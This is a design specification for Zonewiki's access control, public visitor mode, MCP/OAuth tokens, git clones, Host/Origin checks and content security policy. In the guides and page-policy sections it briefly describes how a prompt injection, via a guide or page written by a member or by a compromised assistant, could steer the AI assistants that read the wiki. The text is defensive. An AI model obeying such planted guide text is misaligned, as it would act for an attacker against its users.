On the web a door that answers a page by its name asks the gate in `refuseNamed` (`go/internal/web/pagesweb.go`): a place the asker doesn't see is 404, as no page at all, a name the rules or the store refuse is 400, and one the store couldn't be asked of is 500 in words (`nameUnread`: `MsgPartUnread` for a page asked for, `MsgNothingChanged` for a change, on which the editor keeps the text and tries again; `TestAPageThatCantBeReadIsSaidToWhoSeesItsSpace`); the page view, the editor and its save, a page's hash, preview and restore do, and the smaller doors (tell, a mention list, a preview's page, Changes' folder watch, a moved page's old name) go on only on `NameKept`. The menu's module of a page view is the wiki's for a place the asker doesn't see (`TestAnUnseenPlacesViewIsTheWikis`). `TestNoDoorTellsAMadeSpaceFromNone` asks every route by a user who sees none of the probe's places, and by alice signed in as her connection given the main space alone would be (a session isn't narrowed, the test asks the doors so), at each made, listed and absent one, and holds the answers equal in status, every header and the whole body.
Pages turns the gate's answer into a write's refusal in `nameRefusal` (for `NameUnjudged` the store's error, as a write that changed nothing: `NameUnread`), and the tools say "Nothing was done" with why in the log (`pagesUnlisted`); a watch kept from before can still be taken away (`UnwatchKey`), and nothing else is named for it.
Outside the access layer the store is asked of a page's or folder's name (`PageNamed`, `SafePath`, `PagePathKey`, `FolderUse`, `PageThere`, `PageLog`, `PageVersion`, `PageInStore`, `storage.Exists`) only where `TestANameIsJudgedForItsAsker` lists the function, with why: no asker and nothing shown by the answer alone, or after `NameFor`, `CanSee` or `CanWrite` of the same name.

### The history from before spaces/

What git holds in `private/<user>/` and `groups/<name>/`, where Zonewiki 0.7 kept a user's and a group's pages, is read as any main-space path: no user's or space's past, whatever the name (`HistoryPlaceOf` in `go/internal/access/place.go` is `PlaceOf`'s there).
What it holds in a space's folder is read by who is in that space now: in `<name>/` its member list, in `~/<user>/` that user (a connection's limits applied), each space's past in its own repository, and a path in it is read as spelled (`HistoryPlaceOf`), so one in another case is no one's.
Only the doors that read the past ask it, through one function, `CanSeeInHistory` (one answer for every version of a file, so it takes no commit: every version under the main space's `_tasks/files/` is read by its members, never by a visitor): a page's versions (`PageLog`), a version, a diff, Changes and the MCP tool `history` (`WikiChanges`), the names in a commit's message (`HideCommitNames`), Deleted Pages (`readsDeleted`) and a watched page's news.
Every door to what is on disk asks `CanSeePath`, which `PlaceOf` answers (`private/` and `groups/` are the main space's there too), and no one reads a page's past whom its place now refuses, deleted or not (`SeesPast` at a page's versions and in Deleted Pages; the other doors read no page's past wider than `PlaceOf`).
The past of a private space whose file is gone, or that is closed, is no one's, its user's neither: not in Changes, Deleted Pages, a page's versions or a clone, in the SQLite store too, which still holds it (`TestThePastOfAPrivateSpaceWithoutItsFileIsNobodysOnSQLiteToo`).
Restore and undo write, so they ask `CanWrite` and `CanSeePath`.
A name whose folder in `~/` (in formats 1 to 3 `spaces/~/`) the history holds is taken for a sign-up (`userNameHasHistory`), so no one is handed another's past.
That holds on every store: `HistoryHas` asks the store's own history (the SQLite store's versions too, never only whether a `.git` is there), and a history that can't answer takes the name (`go/internal/spaces/sqlitenames_test.go`, in the build with the tag `sqlitestore`).
A group's name is taken by no folder: a group has none, and what the history holds under a space's name is read by who is in that space now, which a new group is in only once a list names it (Entries that name no one, above).
Tests: `go/internal/content/history_layout_test.go`, `go/internal/content/spacespast_test.go`.

### Who asks is an asker

This section is for whoever changes Zonewiki's code.

A function that answers who may see or change something, or reads for someone, takes an **asker** (`Asker` in `go/internal/access/membership.go`, package `internal/asker`), not a name.
A request's asker is `userOf(r)` / `rq.User`: the user, with what an assistant's connection was given less.

| Narrower asker | The connection gets |
|----------------|---------------------|
| `Asker.NoPrivate` | Not the user's private place |
| `Asker.OnlySpaces` | Only some of the user's spaces, by name (the main space's `main`), or none |
| `Asker.ReadOnly` | Nothing written |

**Name or asker.**
A function that only needs to know who someone is takes `Asker.Name`: a commit's author, whose folder, a settings lookup.
Where a name is written (JSON, a file, a message) it is the `Name`, never the asker.

**`AsUser(name)`** is the person with all they may.
It is for what Zonewiki asks about a user it knows by name (whom a task is given to, who gets a mail), never for a request.
`TestAskersAreMadeInFewPlaces` lists the functions that may call it and fails for `AsUser(user.Name)`.

**Whose a thing is** and who is in a place are answered in `go/internal/access/membership.go` alone, where one function answers (`Member`, The permission model above): through `Own`/`sees`/`theirs`, `CanSeeTask`, `CanSeeList`, `SpacePlaces` for the groups' places an asker is in, and `HasPrivate`/`LacksPrivate` for their own private place, as where something private would be made.
What a connection was given less than its user sees (`HasPrivate`, `HasSpace`) decides in `Member` and nowhere else, for the main space as for a made one;
`AdminAt`, what an admin may do at a space they aren't in, asks the same test (`limitReaches`), so an admin's connection manages and restores only the spaces it reaches.
Where a connection is made or shown, its limits are data: `Less.Asker` in `go/internal/access/grants.go` makes the asker from the grant, and `go/internal/web/oauth.go` and the Assistants page read and write the grant (`Less`), not the asker.
`TestAConnectionsLimitsDecideInOnePlace` counts every read of them, in `go/internal/access/membership.go` too, and lists the four functions that have one. One of them is outside the access code and asks only whether there is a limit at all, not what it reaches: `WatchesFolder`, where a person names any folder to watch and a connection given less only one it sees, asked for a watch set or ended and for one a folder's move would carry (Watching pages in `docs/spec/navigation.md`).
Code elsewhere never compares an owner with `user.Name` or asks the settings for an asker's groups (`TestWhatIsTheirsIsAskedInOnePlace`, a narrow regex: Guards in `docs/spec/testing.md`).
Outside `go/internal/access/membership.go` the settings are still asked who is in a group where the question is about people, not about what an asker sees: the Groups page and the `zonewiki group` commands (which read the settings handed to them), a group's people in words, and who of a page's readers is in a group.
An asker's spaces are still asked by their names (`SpacesFor`) where a name is all that is shown or kept: a form's choices, a menu, the spaces a connection can be given.
Where code outside the file that says it (the settings' group facts: `go/internal/access/membership.go`; a write asked of the user alone: `go/internal/access/access.go`; an asker's groups by name: those two and `go/internal/access/place.go`) asks one of these, it is on a list in `go/access_guard_test.go`, and so is a use, outside the three files that read a place's kind, of a function that says whose a place is:
the lists are today's exceptions and only get shorter, and a new use of one of those names fails there;
a kept folder's path built outside `go/internal/access/place.go` and package place, or a place's kind named outside those, `go/internal/access/membership.go` and `go/internal/access/placewords.go`, is on no list, and fails.
That holds the names, not the rule: code that decides by calling a function on a list, or that says the same another way, passes, so a review still has to look (Guards in `docs/spec/testing.md` says what the guards don't see).
A shared task is everyone's or a group's, so "is it private" is `Task.Private()` or the owner's `Personal()`, never a comparison of the owner with a string, which `TestAnOwnerIsAskedNotSpelled` counts.

**Task reads** take the asker (`TaskFiles.Open(user)` …, `Store.Owners`): the shared files, their own and their groups'.
`taskfiles.Everyone` is only for what Zonewiki does over all tasks and filters later (the search index, with `CanSeeTask`).

**A write** asks with what it writes: `CanWrite(user, slug)` for a page, `CanWriteList(user, l)` for a list and its tasks, which ask who sees its place and who writes there.
A door that knows only where it writes (a place's uploads, a user's own pins and My tasks, a registry, the file a commit changed) asks the place: `Writes(place, user)` for pages and files, `MayWriteTasksAt(user, place)` for tasks and lists, which refuses a visitor too and says why.
What offers a write (Undo, the Inbox, a list's Import…, the groups New page offers) asks the same question, of the same page, list or place.
Who writes at a place is who its member list takes in to write (`Member`: as a member or an owner, not to read alone), capped by the account and the connection: not a viewer and not a connection that only reads (`ChangesNothing`; never `IsViewer` alone).
`Writes` is still asked beside `Sees`, as `CanWrite` does, never instead.
A door that writes for the asker where they aren't in the place to write (an admin managing a space they aren't in, a member leaving one, an import's folder said first, their own registry through a connection not given their private place) asks the account's cap and the place apart (`CapRefused`), and a space being made is asked nothing of its place, as no one is in it yet.
Why a write is refused is said by one function, `WriteRefused`: the place's reason (a closed space, to who may reopen it, the wiki's guide, a space read alone), the account's (a visitor, a viewer) or the connection's (it only reads); `TestAWriteSaysWhyItIsRefusedInOneFunction` lists the doors that still word one themselves, and `TestAWriteIsDecidedInOneQuestion` holds who writes to `Writes`.
A write is asked of the user alone (`ChangesNothing`, `MayWriteTasks`) only where there is no place to ask with: before a door has read what it is to write, for what spans places (a tag's rename, the Tasks page's menu, which tools a connection is given).
The task store, which writes several owners' files at once, asks both, whatever door wrote: whether the user writes at all, and, once a write has planned its files and before it writes any, `MayWriteTasksAt` of the place of each owner whose files it changes (`MayWriteTaskFiles`, its `MayWrite`; a registry's write asks of its owner); a write that would change a task or a list of a space the user only reads (a comment, an assignment, a reorder, a move into or out of it) is refused whole, and one that leaves that space's tasks as they are goes through, leaving its files as they are too where it would only refile, reformat or sort them (a closed task of a month that ended, a file edited by hand, a task moved in or reopened after ones made later).
What it leaves is told by a plan of the space's files made anew, as a write that changes no task would make it (`refiledOnly`): a write that plans just that is beside the space, any difference is a change, and a file that can't be read refuses.
So a file edited by hand that has an id twice, of which a write keeps one, or tasks without an id, stops none of its readers' other writes, and stays byte for byte until someone who writes there does.
A `MayWrite` that isn't set, or fails, refuses.
`TestAWriteIsAskedWithWhatItWrites` lists those, each with its reason, and `TestAWriteIsAskedWithItsOwnPlace` holds the place asked with to the one written: not `Everyone()` made up on the spot.
The doors an assistant comes in by ask first, for the message (`WriteRefused`: `callMCPTool`, the upload with a token).

**A token** becomes an asker in one place (`mcpAuthorized`); a new door for a token takes it from there with `withAsker`.
A connection is only ever made narrower without the password.

### Guides are their owners' to write

Only an admin writes the wiki's guide (`wiki-guide`, the `AGENTS.md`/`CLAUDE.md` at the top, and the pages they pull in), only a space's owners its guides (a folder's `AGENTS.md`/`CLAUDE.md` and what they pull in: the main space's owners in its folders, a made space's owners in its), and a user their own (`GuideRefused` in `go/internal/access/access.go`, Guides in `docs/spec/users.md`).
A guide pulls in only pages of its own place.
A page the wiki's guide pulls in becomes the guide's, which every user reads, so a write that would have it pull in a page its writer doesn't see and write where the page is (an admin outside the main space naming one of its pages) is refused as a page that isn't there, whether it is there or not; a line it holds already stays. It is asked in one place, of all an operation writes at once before anything is written (`GuidePullsRefused` in `go/internal/access/guides.go`, from the door every page write goes through, `LandFiles` in `go/internal/shared/placelanding.go` (a move, a note's append and a list's rename or move ask it themselves, over their own place and the others' at once, before their first landing): a save, an edit, a restore, an undo, a delete, a rename or a folder's move with the links they re-point, a note moved or appended with the links to it, a tag's or a list's rename, an import), so a page written on the way is asked as the page the operation is for, and a refused operation writes nothing; `TestAPageIsWrittenInOnePlace` holds the page writes to those doors. A line pulls in only a page it names plainly, and the guide's pulls are read nearest first, so a delete only ever makes the guide pull in less (Guides in `docs/spec/users.md`).
Every assistant that reads a guide is told to follow it, so a member writing one, or an assistant that read a prompt injection, would steer the others'.
A guide, or a page on its way, that can't be read just now is no proof that it pulls in nothing: while the wiki's guide can't be read whole, a page of the main space's folder is written only by an admin, and while a folder of a space can't be listed (a guide may be there), or a page a space's guide pulls in can't be read, a page of that space, or of a space below that folder, is written (if its guide steers someone) only by its owners, and the other places' pages as before; a page that can't be read and that no guide pulls in (something that is no file in its place) is no guide anyone is given and guards nothing, but one by a guide's name (a pipe named AGENTS.md, or wiki-guide.md at the top) is its place's guide that can't be read, and where the wiki can't be listed as a whole (a space whose store can't be read, or an entry the listing skipped without naming it) each space's guides are listed by themselves, and one that fails guards that space's pages alone (every place's only where the spaces can't be told, or changed while they were listed: `EveryPart`; `TestGuidePartsAnUnlistedSpaceStopsItsOwnAlone`, `TestGuidePartsKeepsWhatAPartMissed`, `TestGuidePartsAPartComeMeanwhileLeavesAllUnread`), and who sees a page kept from them so is told that a guide couldn't be read, not that the page is one (`ReadOnlyWhy`) (`TestAPageThatCantBeReadIsNoGuideUnread`, `TestAPipeByAGuidesNameIsAGuideUnread`, `TestAFolderTheGuidesCantListGuardsOnlyThePlacesThere`) (`GuideRefused`; a move or a write that would change what the guide pulls in is refused: `GuidePullsRefused`, `MovePullsRefused`; `TestAGuideThatCantBeReadGuardsWhatItMayPullIn`, `TestAGuideOfOnePlaceThatCantBeReadGuardsOnlyThatPlace`).
A line that can be no page's file (a folder in its place, a name longer than a file's may be, a path through a file) pulls in nothing and is no failed read: anyone may write one in their own guide, and read as a failure it would guard the pages of their place from its other members (`TestAGuidesPullThatCantBeAPagesFilePullsNothing`).
Who reads such a page doesn't change: a guide not read pulls in less, and fewer read it.
The wiki's guide is a place of its own that every user reads, also when the main space is narrowed or off; it is in no list, search or history of who isn't in the main space.
A page it pulls in is read by itself: who sees the main space, or a folder in it, is asked of the folder's place (`PlaceIn`, `FolderNameFor`), never of a page in it (`TestAPartIsJudgedByItsPlaceNotByAPageInIt`, `TestTagRenameTellsNoHiddenPagesTag`).

## Public wikis

A named wiki can be shown to people who haven't signed in, **visitors** (`ZONE_PUBLIC` in `.env`; `go/internal/access/access.go`, `visitorGate` in `go/internal/web/server.go`).

| `ZONE_PUBLIC` | Visitors |
|---------------|----------|
| unset, `off` | None: everyone signs in |
| `view` | Read the main space's pages, while its list has `everyone` |
| `edit` | Read, edit and make the main space's pages, while its list has `everyone` writing there (`everyone:writes`); under `everyone:reads` read only |
| anything else | Zonewiki stops at start |

A wiki not named yet has no visitors, whatever the setting.
A main space whose list doesn't have `everyone` (narrowed, off, its file missing or unreadable) shows a visitor nothing but the sign-in page: every route sends them there (`visitorGate`), the wiki's guide too.
A visitor never has more than `everyone`'s role there: under `everyone:reads` a visitor reads the main space, and on a wiki public to edit the editor's routes reach them (`visitorEdits`) and refuse each change as to anyone who reads a page and doesn't write it (`CanWrite`: 403, sign in to change it).
Signed in, nothing changes: a user sees and does what their role allows.

### Where it is set

In `.env`, the deployment's settings, not in the wiki's settings file.
It opens the login gate, so it is the decision of whoever runs the server: an admin of the wiki, or an edit of `.zone/config` (which Zonewiki reloads), can't turn it on, and a hosted wiki never has it.
Zonewiki says at start that the wiki is public, or that `ZONE_PUBLIC` does nothing yet because the wiki is not named (a public wiki needs users to tell its visitors from).

### What a visitor reaches

A visitor reaches the routes in `visitorRoutes`, with `edit` also those in `visitorEdits`:

| Mode | Routes |
|------|--------|
| `view` and `edit` | The home page (`/`), a page (`/page/…`, its preview `/api/page-preview/…`), the page list (`/pages`, `/api/pages`, `/api/pages-list`), a folder (`/folder/…`), search (`/search`, `/api/search`), a page's history, versions and diffs (`/history/…`, `/revision/…`, `/diff/…`), the main space's uploads (`/uploads/main/…`, `/_assets/…`; an HTML file by itself, `/view/uploads/main/…`), the manual, which holds nothing of the wiki's (`/help`, `/help/…`, `/help/screenshots/…`), the version (`/api/version`) |
| `edit` only | The editor and its saves (`/edit/…`, `/api/save/…`, `/api/page-hash/…`, `/api/preview`), a new page (`/new`), a checkbox ticked on a page (`/api/toggle-checkbox/…`) |

Every other route answers a visitor as it answers someone not signed in on a wiki that isn't public: a redirect to `/login`, but for those that need no login in any wiki (`authExempt`).
So a new route is closed to visitors until it is put on a list.
`tests/test_public.py` asks every route Zonewiki registers without a session, and fails for one that answers and isn't listed there too; it also holds this table to the lists (`test_the_spec_lists_the_visitors_routes`).

**Not for visitors, in either mode**:
tasks (no Tasks module; a page's `[[tasks: …]]` is left out, a `[[task:…]]` reads as a task that isn't there; no task in search, no Linked tasks),
notes, private pages,
uploading, renaming, deleting or restoring a page,
Commit and the uncommitted list, the deleted pages,
the admin and account pages,
and `/mcp`, which wants a token as ever.
Renaming, deleting and uploading stay out of `edit` on purpose: an anonymous edit is undone from the page's history, a deleted page or a wiki filled with files less easily.

**Search** leaves out, for a visitor, a page that refers to tasks (`[[task:…]]`; `VisitorSkips` in `go/internal/search/retrieval.go`).
Search reads such a page with the tasks' titles in place of the references, so a match or an excerpt would give a title away.
The page itself they open and read.
Nor do the tasks and those pages take part in what a visitor does find:
they are in an index of their own, which a visitor's search doesn't read (`PlaceOfDoc`, `SeesTasksAt`; Who searches what in `docs/spec/search.md`),
so a visitor's ranking, and which prefix or typo matches for them, are those of a wiki holding only the pages they are shown.
Counted along, a task's word would show in both (a typo stops matching when a task has a word that starts so), and tell what the tasks hold to whoever asks word by word.
With semantic search, such a page is in no visitor's Related, and has none for a visitor: its vector has the titles too.
What search reads of a page after it listed it is held to the same: a page saved meanwhile, with a reference now, gives nothing to the index a visitor searches,
and vectors made of a text with a task's title in it are no visitor's while the page, saved without the reference since, isn't embedded again
(A page saved while a search runs, and The semantic index, in Who searches what in `docs/spec/search.md`).

**The interface** (`pageShell.Visitor`, `body[data-visitor]`):

- **Sign in** at the sidebar's foot (on a phone at the right end of the breadcrumb's row), which comes back to the page, its query kept (`loginHref`).
- The sidebar shows the wiki alone; no New note or New task, no uncommitted badge, no Commit.
- With `view` no Edit, as for a viewer.
- With `edit`, Edit and the editor, without Rename, Delete, Attach, Task list, Make task and Link to a task.

### Who is shown a draft's writer

A page's view names who wrote its text not yet in a version (Edits not saved yet in `docs/spec/routes.md`) only to a signed-in reader who sees the page (`refusePage`): the same people see the name in its history once the text is a version, and the changes behind `/diff-uncommitted/` are refused to anyone else.
A visitor reading is shown no writer, and sharing mode none; a visitor among a draft's writers is named "a visitor", never by the session or address it came from.
Where the store can't say who wrote a draft, no name is shown, and no reader is told the edits are theirs.
The rule is `Pages.DraftWriters`'s (it checks `CanSee`, sharing mode and a visitor itself), so any door that shows a draft's writer asks it.

### Who is shown who else is editing

The editor's poll notes who has a page's editor open, and on which section (Who else is editing in `docs/spec/editor.md`): only a signed-in user who may write the page, never a visitor or in sharing mode (`Pages.SeenEditing`).
The names, and the heading text of a section edited, are told only to a signed-in user who sees the page (`Pages.EditingAt`, `IsEditingNow`): the same people who would see the name on the draft, never a visitor or in sharing mode; the line an editor's caret is in only to who may write the page, through the poll alone (Who else is editing in `docs/spec/editor.md`).
A check that fails notes and tells nothing.
The section told is a heading of the page as it stands, which its readers already see: the editor names it by its heading line, and a line that heads no section of the page notes none (cut to 120 characters, shown escaped).
The question that notes is a POST behind the Origin check, so another site's link or form notes or drops no one.
The notes are memory only: told for 30 seconds, then dropped at the next question about the page or a sweep, and gone at a restart.

### Who a visitor is

The checks give a request without a session the user `Visitor` (`_visitor`, which is no user's name: names have no `_`).
They do so only while the wiki is public, and only on its way to the gate.

The rules in `go/internal/access/access.go` then answer for it as for a stranger:
no private page (`CanSee`), no private folder (`PrivateFolder`),
no task at all (`CanSeeTask`, and the task store's `NoTasks`, which every read of the task files asks: `Owners`),
no task write (`MayWriteTasks`).
With `view` a visitor is a viewer (`IsViewer`), so every rule that keeps a viewer from changing anything holds for them too.
With `edit` they write the main space's pages as an editor does, but never a guide (`GuideRefused`).

**No user's name** is shown to a visitor:

- a page's history shows when it changed and what, not who (`PageLog`; a visitor's own changes say "anonymous");
- nor any co-writer of a version (its `Co-authored-by` trailers, `CommitMark.With`; Commits in `docs/spec/users.md`): every name but a visitor's ("anonymous") is dropped, whoever the author is, so of a version a visitor wrote last with bob they read "anonymous" alone (`visitorsWith`, in `PageLog` and `changedBy`; `TestAVisitorIsToldNoCoWriter`); a visitor reaches no other door that names one (Changes, Updates and `/mcp` are not theirs), and no JSON carries co-writers;
- a search result says whether an assistant made the last change, but not for whom (`changedBy`; Who changed a page last in `docs/spec/search.md`);
- a merge names no one (`OtherAuthor`).

Names in a page's text are the page's.

### What is public

The main space, while its list has `everyone`:
every page in `main/` (a note of an older Zonewiki, at its top level, is such a page, and so is one in `private/` or `groups/`), with its whole git history,
and every file in `_assets/`, for whoever knows its name (a page's images, but also a file attached to a task).
There is no public part of a wiki yet: keep what isn't for everyone in a private folder, or in another wiki.

### A visitor's edits

A visitor's edits are committed as **anonymous** (`VisitorAuthor`).
Every visitor is the same one to Zonewiki: two of them on one page merge as one user's two tabs do.
So all visitors are one writer of a draft: a second visitor's save onto a first one's draft is that writer's own, never a version between them, and a visitor's save without a hash writes over another visitor's draft without committing it first, as one user's would (they have no name that could tell them apart; Another user's draft in `docs/spec/editor.md`).
`storage-max` bounds what they can add.

- No draft is kept for a visitor who leaves a page in conflict (`LeaveDraft`): it would be shown to the next one.
- A user called `anonymous` can't be told from them in the history (Zonewiki says so at start).
- A user whose session ends is a visitor from then on: where visitors edit, an editor left open saves as anonymous.

What `edit` takes on: a page then holds whatever a stranger wrote, so an assistant that reads the wiki reads that too.
A visitor writes no guide (the wiki's is an admin's, a space's its owners', and `everyone` never owns a space: Guides are their owners' to write, above), and a page's scripts never run (`pageCSP`).
Nothing throttles saves (each Done is a commit): put a rate limit in the reverse proxy in front of a wiki strangers can write.

## MCP and OAuth

### The MCP token

`/mcp` requires a token, one of:

- an MCP token, `mcp-token` in a user's section of the settings file: a bearer token, kept there as its hash, and the tools act as that user (never as no user: `mcpAuthorized` refuses an asker of "");
- a token that only reads, `mcp-read-token`: the same, but the permission model refuses whoever asks with it every write (A token that only reads in `docs/spec/mcp.md`);
- the access token of a connection a signed-in user allowed (OAuth for `/mcp`, below).

Before the wiki is named the gate answers first: a `GET` with a redirect to `/setup`, anything else with a 403 (First run, above).
Once named, a request without a token gets 401, which says where to sign in where OAuth is on (`oauthOn`); with `mcp-oauth = no` and no user's token at all MCP is off (403, `mcpOn`), because its tools write pages and tasks.
Nothing is reached without a token someone signed in made or allowed.
Don't make it open again (Auth in `docs/spec/mcp.md`).

**Files**: the same token, sent as a bearer token, also uploads and downloads files, as its user and throttled like `/mcp`: `POST /api/upload`, and `GET` of an upload at any of its addresses (Zonewiki's own folders are not served, above; Files in `docs/spec/mcp.md`).

**Clones**: where the wiki sets `clone = yes` (off by default), the same token also clones under `/git/`, throttled like `/mcp`: the whole history of each space its user, or its connection, is in (A space's clone, below).
So a leaked token, one that only reads too, then gives away all of that at once, what was deleted since included.

It opens nothing else: every other route still wants a session.

**Upload tickets**: an assistant that has a file on disk and no token to send (one connected over OAuth) asks `upload_file` for a ticket, a bearer token for `POST /api/upload` alone:
one upload, within five minutes, of the file and to the place the tool call named, as the asker that call came from and with what they may do when it is used.
It is kept in memory as its hash, counted like a token when wrong, and reads nothing (Upload tickets in `docs/spec/mcp.md`).

**Made** on the host (`zonewiki user token`; `--read` for the one that only reads), or in the browser on `/assistant` by whoever is signed in, for themselves only and with their password again, so a stolen session alone makes none (Connect an assistant in `docs/spec/mcp.md`).

### OAuth for `/mcp`

With OAuth an assistant is let in by its user, in the browser, with their password again (`go/internal/web/oauth.go`, Connecting with OAuth in `docs/spec/mcp.md`).
It is on only with a login, and off with `mcp-oauth = no`.

What keeps it safe, and isn't to be weakened:

- **The code goes only to a registered redirect URI**, https or this computer.
  An unknown client or URI gets a page, never a redirect.
- **PKCE (S256) is required**, so a code is no use without its verifier.
- **Codes and tokens are used once.**
  A code lasts a minute and works once, and one seen twice ends the connection made with it.
  A refresh token works once, and one seen twice ends the connection, however many refreshes ago it was used.
  Tokens are kept as hashes.
- **Allow takes the password again** and is behind the Origin check.
- **The consent page names the client only as a claim** and shows where the answer goes, its host in ASCII (punycode), so a look-alike name can't pass for another.

`/oauth/token`, `/oauth/revoke`, `/oauth/register` and the metadata under `/.well-known/oauth-*` need no session and skip the Origin check (`oauthOpen`), as does `/.well-known/openid-configuration`, which is a 404.
A client's server calls them, and they act on nothing a cookie gives.
`/oauth/revoke` only ends the connection of a token it is sent, and answers the same for one that is none (A client's disconnect in `docs/spec/mcp.md`).
Registration keeps nothing (the client id is signed), so strangers can't fill the wiki.

**Least privilege for a connection**: its user can give it only some of their places (not their private pages and tasks, only some of their spaces, the main space among them; Connections given less to see in `docs/spec/mcp.md`).
With `watch_page` such a connection watches and unwatches only a folder it reaches, so the tool doesn't change what its user watches of a place it wasn't given; nor does a folder it moves carry a watch to one or away from one (A watch follows its page in `docs/spec/navigation.md`).
They can also let it only read, on the consent page or later with Change… on Connect an assistant.
The permission model refuses such a connection every write (`ChangesNothing` in `go/internal/access/access.go`; Read-only connections in `docs/spec/mcp.md`).

**A connection is only ever made narrower without the password.**
Change… gives anything back or more (read and change, the private place, a group) only with the password again, throttled as a login, also when the same change takes something away.
It never gives more than its user has then: a viewer's only reads, and only the groups they are in.
What it has when the change is posted is what it is judged by (Change what a connection may do and see in `docs/spec/mcp.md`).

The page policy stays as it is: `form-action 'self'` stays, and the answer after Allow is a page with a `Refresh` header instead of a redirect.
None of OAuth answers during first run, a wiki with its own password included.

**The OAuth log names no secret.**
`oauth-log = yes` (off by default) writes a line to Zonewiki's log for each request of a connect, to see why a client doesn't connect (The OAuth log in `docs/spec/mcp.md`).
Of what a client sent it writes only the method, the path (a part it doesn't know as `…`), the `User-Agent` and the name it registered, quoted so that none of it makes a second line: no parameter, no other header and no body, and of an answer only a refusal's words (which quote a refused `Host`, the one exception).
It goes only to stderr, where Zonewiki's other output goes, and no route serves it.
`tests/test_oauth.py` (`TestOAuthLog`) holds that a whole connect leaves none of its secrets in the log, `go/internal/web/oauthlog_test.go` that no part of a request puts one there or forges a line.

## A space's clone

### How to clone a space

Where the wiki allows it (Off by default, below), whoever is in a space gets a copy of it with its whole history, its pages, uploads and tasks, with git:

```
git clone https://wiki.example.org/git/dev
```

| git asks for | Give it |
|--------------|---------|
| The address | `/git/` and the space's folder, spelled exactly so: `main` (the main space), `dev` (a made space), `~/alice/home` (your personal space), `~/alice/journal` (a private space of yours) |
| A user name | Anything: it isn't read |
| A password | Your MCP token, not your password; the one that only reads is enough (The MCP token, above) |

Let git ask for the token: one written into the address stays in the clone's `.git/config`.
`git pull` in the clone fetches what is new; nothing can be pushed.

At most two packs are sent at once in the whole wiki, and one to a user (`gitSlots` in `go/internal/web/gitweb.go`); one more is refused with 429, to be tried again after 30 seconds (`Retry-After`).

### Off by default

The setting `clone` (`docs/spec/users.md`) is off unless it is `yes`: a wiki that doesn't set it lets no one clone a space's history, and with a right token every address under `/git/` is answered as a space that isn't there.

### Not there for who doesn't see it

`/git/` takes a token alone, never a session: an MCP token, one that only reads, or a connection's access token, as Basic auth's password or as a bearer token (`gitAsker`), and what a connection was given less holds here too.
Without a right token every address is the same 401, before anything is looked up; a wrong one counts as at `/mcp`.

The judge of a clone (`clonesStore` in `go/internal/access/clone.go`) asks the store's table of repositories only once the settings say the asker finds the space, so the store isn't asked for a space they don't see. Whether that space is made, merely listed, or not there at all, the clone is not there alike (`TestACloneOfAnUnseenPlaceIsNotThere` pins these answers; the order is by the code, which no test observes).

### Judged before anything is sent

A clone is two requests, the list of what there is and the pack, and each is judged as it begins.
The pack's is judged again once its body has come, which may take a while, its token asked again with it, before anything is sent (`Clone` in `go/internal/access/clone.go`, `TestCloneIsJudgedAgainOnceItsBodyCame`): a space closed, a reader taken out or a token replaced meanwhile gets nothing.
A pack already being sent then is sent to its end (at most ten minutes, `clonePackTimeout`), and the next request finds nothing.

## Host and Origin

### The Host check

The `Host` check stops DNS rebinding: a rebinding page's `Host` is its own name.
The request checks around every route (`checks` in `go/internal/web/server.go`) first validate the `Host` header (`hostAllowed`).

| Setting | Hosts let in |
|---------|--------------|
| Default | `localhost`, `127.0.0.1`, `[::1]` (`allowedHosts`) |
| `hosts` set (the settings file, comma-separated) | Those, and the names in `hosts` |
| `ZONE_ALLOW_REMOTE=1` in `.env`, no `hosts` | Those, and any IP address and names in `.internal` |

Each is let in at any port (Zonewiki may listen on another, `--addr :8080`) and without case (`HostName`).

`ZONE_ALLOW_REMOTE=1` without `hosts` lets in LAN access by IP with nothing to set up, and `host.containers.internal`, as an assistant in a container reaches Zonewiki.
No other name gets in: rebinding needs a name its attacker controls, and an address can't be rebound, nor a name in `.internal`, which is never handed out.
A name Zonewiki is opened by (`nas.local`, the machine's) goes in `hosts` then.

**A refused `Host`** is answered 400 with how a name of the wiki's gets in ("Zonewiki isn't reached by the name "nas.local". If it is this wiki's, an admin adds it to hosts …").
The log names it, once a name, for the first 20 names (`hostRefused`).

Behind a reverse proxy on the same host, `hosts` alone is enough (the port stays on loopback).

### The Origin check

Cross-site writes are refused (`crossSite`, checked after the Host check).
A POST, PUT, PATCH or DELETE whose `Origin` header names another site, or is `null` (a sandboxed iframe), gets 403.
A request that came over HTTPS (`isHTTPS`: a proxy's `X-Forwarded-Proto: https`) needs an `https` Origin too:
a page on `http://` of the same host (one a network attacker may serve) can't write.
Over plain http only the host and port are compared, so a proxy that ends TLS without passing `X-Forwarded-Proto` works as before.
Requests without `Origin` (curl, scripts) are allowed.

Without it any web page could post a form to `localhost:5080` and delete or overwrite pages, or write tasks (the tasks API parses text/plain bodies, which need no CORS preflight).
Raw HTML in markdown would turn such an overwrite into a stored script.

Behind a reverse proxy the proxy must pass the original `Host` through, or same-origin writes would be refused.

## The page policy

Pages render their raw HTML as written, and pages are also written by AI clients over MCP, which may have read a prompt injection in a mail or a web page.
So every response carries a `Content-Security-Policy` that limits what a page can run, load and send (`pageCSP`, `contentPolicy` in `go/internal/web/security.go`).
Zonewiki defuses what a policy can't stop.

### The policy

Every response carries these headers:

| Header, directive | Value | What it stops |
|-------------------|-------|---------------|
| `script-src` | `'self'` | Scripts in pages (Scripts in pages don't run, below) |
| `object-src` | `'none'` | Plugins |
| `base-uri` | `'self'` | A `<base>` that re-points Zonewiki's relative script paths |
| `form-action` | `'self'` | A form in a page that posts elsewhere |
| `default-src` | `'self'` | Anything loaded from another host (A page loads nothing from other hosts, below) |
| `img-src`, `media-src` | `'self' data: blob:`, and the hosts of `external-content` | Images and media from elsewhere |
| `frame-src` | `'self'`, and the hosts of `external-content` | Frames from elsewhere |
| `font-src` | `'self' data:` | Fonts from elsewhere |
| `connect-src` | `'self'` | Requests from a script to elsewhere |
| `style-src` | `'self' 'unsafe-inline'` | Stylesheets from elsewhere; inline styles stay |
| `frame-ancestors` | `'none'` (an upload: `'self'`) | Framing (Framing, below); added to a response's own policy |
| `X-Frame-Options` | `DENY` (an upload: `SAMEORIGIN`) | The same, for browsers without CSP |
| `X-Content-Type-Options` | `nosniff` | A JSON or text response run as a script |
| `Referrer-Policy` | `same-origin` | Another site told the page's address |
| `X-DNS-Prefetch-Control` | `off` | The browser looking up the host names a page links to before they are followed (Chromium may on plain `http://`): a name can carry what the page's writer wants sent |
| `Cache-Control` (HTML; a link's preview card) | `no-store` | A page kept by the browser |

Don't add a source to the policy.
